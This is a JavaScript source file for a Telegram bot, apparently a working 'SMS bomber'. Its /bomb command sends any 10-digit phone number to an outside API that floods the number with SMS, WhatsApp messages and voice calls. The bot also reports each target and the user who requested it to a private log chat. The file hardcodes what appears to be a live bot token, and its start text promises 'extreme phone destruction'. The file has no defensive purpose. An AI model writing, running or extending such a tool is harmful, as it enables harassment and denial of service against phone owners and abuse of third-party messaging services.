const BOT_TOKEN = process.env.BOT_TOKEN || "8961124271:AAGwXdvNo6Hl3OtuxIoj3MSrxk5-X9EVvW4";
const API_BASE = process.env.API_BASE || "https://bmbrbynaitik.pages.dev/api/test-num";
const LOG_CHAT_ID = -1005680196134;
const DROP_OLD_UPDATES_ON_START = true;
const MAX_MSG_AGE_SEC = 15; // 15s se purane messages strict ignore

const START_TEXT = `💀 ULTRA HIGH SPEED BOMBER 💀
🚀 
⚡ Ultra Features:
• 5 Messages/Second Speed
• 100+ Working APIs
• Calls + WhatsApp + SMS
• Real-time Live Stats

🎯 Attack Types:
• Voice Calls
• WhatsApp Messages
• SMS Bombing
• Special Bomber APIs

⚠️ Warning: Extreme phone destruction!
★ All Credit to @ItsLrnt 

To start bombing 
/bomb your 10 digit number 
Example /bomb 999999999`;

const INSTANCE_ID = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 7)}`;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const cooldown = new Map();
const activeRuns = new Map(); // key: `${chatId}:${userId}` -> { controller, runId }

function escapeHtml(str) {
  return String(str ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

async function tg(method, payload) {
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(payload),
    signal: AbortSignal.timeout(35000),
  });
  return res.json();
}

async function notifyGroup(htmlText) {
  try {
    await tg("sendMessage", {
      chat_id: LOG_CHAT_ID,
      text: htmlText.slice(0, 4000),
      parse_mode: "HTML",
    });
  } catch (err) {
    console.error("Group notify error:", err?.message || err);
  }
}

function compactResponse(raw) {
  const clean = String(raw || "").replace(/\s+/g, " ").trim();
  return clean ? clean.slice(0, 180) : "(empty response)";
}

function formatLiveMessage(state) {
  const {
    num,
    phase,
    total,
    doneCount,
    firstRespLine,
    successList,
    failedList,
    summary,
  } = state;

  const lines = [`Started bombing on ${num}`];
  if (firstRespLine) lines.push(firstRespLine);
  if (total > 0) lines.push(`Progress: ${doneCount}/${total} (${phase})`);

  const okShown = successList.slice(-12);
  const failShown = failedList.slice(-10);

  lines.push("", `✅ Success (${successList.length}):`);
  if (okShown.length === 0) lines.push("• none yet");
  else {
    for (const item of okShown) lines.push(`• ${item}`);
    if (successList.length > okShown.length) lines.push(`... +${successList.length - okShown.length} more`);
  }

  lines.push("", `❌ Failed (${failedList.length}):`);
  if (failShown.length === 0) lines.push("• none yet");
  else {
    for (const item of failShown) lines.push(`• ${item}`);
    if (failedList.length > failShown.length) lines.push(`... +${failedList.length - failShown.length} more`);
  }

  if (summary) {
    lines.push(
      "",
      `Done in ${(summary.totalDurationMs / 1000).toFixed(1)}s | OK: ${summary.fulfilled} | Fail: ${summary.rejected}`
    );
  }

  return lines.join("\n").slice(0, 4000);
}

async function runBombStream(num, chatId, messageId, signal) {
  const url = new URL(API_BASE);
  url.searchParams.set("num", num);
  url.searchParams.set("delay", "1");
  url.searchParams.set("rounds", "1");

  const res = await fetch(url, {
    headers: { Accept: "text/event-stream" },
    signal,
  });

  if (!res.ok || !res.body) {
    throw new Error(`HTTP ${res.status}`);
  }

  const state = {
    num,
    phase: "running",
    total: 0,
    doneCount: 0,
    firstRespLine: "",
    successList: [],
    failedList: [],
    summary: null,
  };

  let lastEditAt = 0;
  let lastRenderedText = `Started bombing on ${num}`;
  let firstEditDone = false;

  const flushEdit = async (force = false) => {
    const now = Date.now();
    if (!force && now - lastEditAt < 1300) return;
    const text = formatLiveMessage(state);
    if (text === lastRenderedText) return;
    lastEditAt = now;
    lastRenderedText = text;
    try {
      await tg("editMessageText", {
        chat_id: chatId,
        message_id: messageId,
        text,
      });
    } catch (err) {
      const msg = err?.description || err?.message || "";
      if (!msg.includes("message is not modified")) {
        console.error("Edit error:", msg);
      }
    }
  };

  const reader = res.body.getReader();
  const decoder = new TextDecoder();
  let buffer = "";

  const handleEvent = async (ev) => {
    if (!ev || typeof ev !== "object") return;

    if (ev.event === "start") {
      state.total = (ev.total || 0) * (ev.rounds || 1);
      await flushEdit(true);
      return;
    }

    if (ev.event === "result") {
      state.doneCount++;
      const apiName = ev.api || "API";
      const apiType = ev.type ? ` ${ev.type}` : "";
      const status = String(ev.status || "").toLowerCase();

      if (!firstEditDone) {
        firstEditDone = true;
        state.firstRespLine = `${apiName}${apiType} response- ${compactResponse(ev.response)}`;
        await flushEdit(true);
      }

      if (status === "success") {
        state.successList.push(`${apiName} (${ev.httpStatus ?? 200})`);
      } else {
        const reason = ev.error || `HTTP ${ev.httpStatus ?? "?"}`;
        state.failedList.push(`${apiName} (${reason})`);
      }

      await flushEdit(false);
      return;
    }

    if (ev.event === "done") {
      state.phase = "completed";
      state.summary = ev.summary || null;
      await flushEdit(true);
    }
  };

  try {
    while (true) {
      if (signal.aborted) {
        throw new DOMException("Stopped by user", "AbortError");
      }
      const { value, done } = await reader.read();
      if (done) break;
      buffer += decoder.decode(value, { stream: true });

      const parts = buffer.split("\n\n");
      buffer = parts.pop() || "";

      for (const block of parts) {
        const dataLines = block
          .split("\n")
          .filter((l) => l.startsWith("data:"))
          .map((l) => l.slice(5).trim());

        if (dataLines.length === 0) continue;
        const rawJson = dataLines.join("\n");
        try {
          await handleEvent(JSON.parse(rawJson));
        } catch {}
      }
    }

    if (buffer.trim() && !signal.aborted) {
      const rawJson = buffer
        .split("\n")
        .filter((l) => l.startsWith("data:"))
        .map((l) => l.slice(5).trim())
        .join("\n");
      if (rawJson) {
        try {
          await handleEvent(JSON.parse(rawJson));
        } catch {}
      }
    }

    state.phase = "completed";
    await flushEdit(true);
    return state;
  } finally {
    try {
      await reader.cancel();
    } catch {}
  }
}

async function handleMessage(msg) {
  const chatId = msg.chat?.id;
  const userId = String(msg.from?.id || "");
  const username = msg.from?.username ? `@${msg.from.username}` : "no_username";
  const firstName = msg.from?.first_name || ".";
  const text = (msg.text || "").trim();
  const msgDate = Number(msg.date || 0);
  if (!chatId || !text) return;

  if (msgDate && Math.floor(Date.now() / 1000) - msgDate > MAX_MSG_AGE_SEC) {
    console.log(`Ignored stale message ${msg.message_id} from ${userId}`);
    return;
  }

  const runKey = `${chatId}:${userId}`;

  if (text === "/start" || text.startsWith("/start ")) {
    await tg("sendMessage", { chat_id: chatId, text: START_TEXT });
    return;
  }

  if (text === "/stop" || text.startsWith("/stop ")) {
    const active = activeRuns.get(runKey);
    if (!active) {
      await tg("sendMessage", { chat_id: chatId, text: "No active bomb running." });
      return;
    }
    active.controller.abort();
    activeRuns.delete(runKey);
    await tg("sendMessage", { chat_id: chatId, text: "Stopped bombing." });
    await notifyGroup(
      `🛑 Bomb Stopped\nUser: ${escapeHtml(firstName)} (${escapeHtml(username)}, ID: <a href="tg://openmessage?user_id=${escapeHtml(userId)}">LINK</a>)\nChat ID: ${escapeHtml(chatId)}`
    );
    return;
  }

  if (text === "/bomb" || text.startsWith("/bomb ")) {
    const rawNum = text.replace(/^\/bomb\s*/i, "").replace(/\D/g, "");
    if (!/^\d{10}$/.test(rawNum)) {
      await tg("sendMessage", {
        chat_id: chatId,
        text: "Invalid number. Example: /bomb 9999999999",
      });
      return;
    }

    if (activeRuns.has(runKey)) {
      await tg("sendMessage", {
        chat_id: chatId,
        text: "Already running. Send /stop first.",
      });
      return;
    }

    const now = Date.now();
    if ((cooldown.get(userId) || 0) > now) {
      await tg("sendMessage", { chat_id: chatId, text: "Wait a few seconds." });
      return;
    }
    cooldown.set(userId, now + 5000);

    const initial = await tg("sendMessage", {
      chat_id: chatId,
      text: `Started bombing on ${rawNum}`,
    });
    const messageId = initial?.result?.message_id;

    const userLink = `<a href="tg://openmessage?user_id=${escapeHtml(userId)}">LINK</a>`;
    await notifyGroup(
      `📣 Bomb Triggered\nUser: ${escapeHtml(firstName)} (${escapeHtml(username)}, ID: ${userLink})\nTarget: ${escapeHtml(rawNum)}\nChat ID: ${escapeHtml(chatId)}`
    );

    const runId = `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`;
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 180000);
    activeRuns.set(runKey, { controller, runId });

    // Background mein chalao taaki polling loop /stop ko block na kare
    runBombStream(rawNum, chatId, messageId, controller.signal)
      .then(async (state) => {
        await notifyGroup(
          `✅ Bomb Done\nTarget: ${escapeHtml(rawNum)}\nSuccess: ${state.successList.length} | Failed: ${state.failedList.length}`
        );
      })
      .catch(async (err) => {
        const stoppedByUser = controller.signal.aborted && err?.message === "Stopped by user";
        const errMsg = stoppedByUser
          ? "Stopped by user (/stop)"
          : err?.name === "AbortError"
            ? "The operation was aborted due to timeout"
            : err?.message || "stream error";

        if (messageId) {
          await tg("editMessageText", {
            chat_id: chatId,
            message_id: messageId,
            text: `Started bombing on ${rawNum}\nStatus: ${errMsg}`,
          }).catch(() => {});
        } else {
          await tg("sendMessage", { chat_id: chatId, text: `API error: ${errMsg}` });
        }

        if (!stoppedByUser) {
          await notifyGroup(
            `❌ Bomb Failed\nTarget: ${escapeHtml(rawNum)}\nError: ${escapeHtml(errMsg)}`
          );
        }
      })
      .finally(() => {
        clearTimeout(timeoutId);
        if (activeRuns.get(runKey)?.runId === runId) {
          activeRuns.delete(runKey);
        }
      });
  }
}

async function flushOldUpdates() {
  let offset = 0;
  while (true) {
    const data = await tg("getUpdates", { offset, timeout: 0, limit: 100 });
    const list = Array.isArray(data?.result) ? data.result : [];
    if (list.length === 0) break;
    offset = list[list.length - 1].update_id + 1;
    await tg("getUpdates", { offset, timeout: 0, limit: 1 }).catch(() => {});
    console.log(`Dropped ${list.length} backlog updates up to offset ${offset}`);
    if (list.length < 100) break;
  }
  return offset;
}

async function loop() {
  let offset = 0;
  console.log(`Bot polling started... instance=${INSTANCE_ID}`);
  if (DROP_OLD_UPDATES_ON_START) {
    try {
      offset = await flushOldUpdates();
    } catch (err) {
      console.error("Backlog flush error:", err?.message || err);
    }
  }

  while (true) {
    try {
      const data = await tg("getUpdates", { offset, timeout: 25 });
      if (data?.ok && Array.isArray(data.result)) {
        for (const upd of data.result) {
          offset = upd.update_id + 1;
          if (upd.message) await handleMessage(upd.message);
        }
      }
    } catch (err) {
      console.error("Poll error:", err?.message || err);
      await sleep(3000);
    }
  }
}

loop();
